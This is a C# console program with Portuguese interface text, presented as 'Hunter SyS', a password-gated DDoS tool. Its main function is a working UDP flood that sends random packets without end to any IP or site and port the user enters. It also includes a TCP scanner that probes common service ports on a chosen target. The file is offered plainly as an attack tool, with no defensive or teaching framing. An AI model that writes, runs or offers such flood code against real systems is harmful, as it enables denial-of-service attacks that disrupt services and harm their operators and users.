using System;
using System.Net;
using System.Net.Sockets;
using System.Threading;

class DDoS 
{
    static string bannerDDoS = @"
=====================================
      MACHINE: HUNTER SyS v2.0
         STATUS: [ARMADO]
=====================================";

    static void Main() 
    {
        Console.Title = "Hunter SyS - Console Operacional";
        string senhaCorretaKey = "0000";
        Console.Write("Key de Acesso: ");
        if (Console.ReadLine() != senhaCorretaKey) {
            Console.WriteLine("Acesso Negado!");
            Thread.Sleep(2000);
            Environment.Exit(0);
        }
        IniciarMenu();
    }

    static void IniciarMenu() 
    {
        while (true) 
        {
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Green;
            Console.WriteLine(bannerDDoS);
            Console.ResetColor();

            Console.WriteLine("\n[1] UDP Flood (IP/Site)");
            Console.WriteLine("[2] Scanner de Portas (IP/Site)");
            Console.WriteLine("[0] Sair");
            Console.Write("\nC:\\Hunter\\Shell> ");
            string op = Console.ReadLine();

            if (op == "1") FerramentaFlood();
            else if (op == "2") FerramentaScanner();
            else if (op == "0") Environment.Exit(0);
        }
    }

    static void FerramentaFlood() 
    {
        Console.Clear();
        Console.Write("Alvo (IP ou Site): ");
        string alvo = Console.ReadLine();
        Console.Write("Porta (ex: 80): ");
        int porta = int.Parse(Console.ReadLine());

        Console.WriteLine("[!] ATACANDO {0}... Pressione CTRL+C para parar.", alvo);
        
        UdpClient cliente = new UdpClient();
        byte[] pacote = new byte[1024]; // Pacote de 1KB
        new Random().NextBytes(pacote);

        try {
            while (true) {
                cliente.Send(pacote, pacote.Length, alvo, porta);
                Console.Write("."); // Feedback visual de disparo
            }
        } catch (Exception e) {
            Console.WriteLine("\nErro: " + e.Message);
            Console.ReadLine();
        }
    }

    static void FerramentaScanner() 
    {
        Console.Clear();
        Console.Write("Alvo para Scan: ");
        string alvo = Console.ReadLine();
        Console.WriteLine("[*] Escaneando portas comuns (21, 22, 80, 443)...");

        int[] portas = { 21, 22, 23, 25, 80, 110, 443, 3306, 3389 };

        foreach (int p in portas) {
            TcpClient tcp = new TcpClient();
            try {
                // Tenta conectar com timeout de 500ms
                var result = tcp.BeginConnect(alvo, p, null, null);
                bool sucesso = result.AsyncWaitHandle.WaitOne(500);

                if (sucesso && tcp.Connected) {
                    Console.ForegroundColor = ConsoleColor.Green;
                    Console.WriteLine("[+] Porta {0}: ABERTA", p);
                } else {
                    Console.ForegroundColor = ConsoleColor.Red;
                    Console.WriteLine("[-] Porta {0}: FECHADA", p);
                }
            } catch {
                Console.WriteLine("[-] Porta {0}: ERRO", p);
            } finally {
                tcp.Close();
                Console.ResetColor();
            }
        }
        Console.WriteLine("\nScan Finalizado. Enter para voltar.");
        Console.ReadLine();
    }
}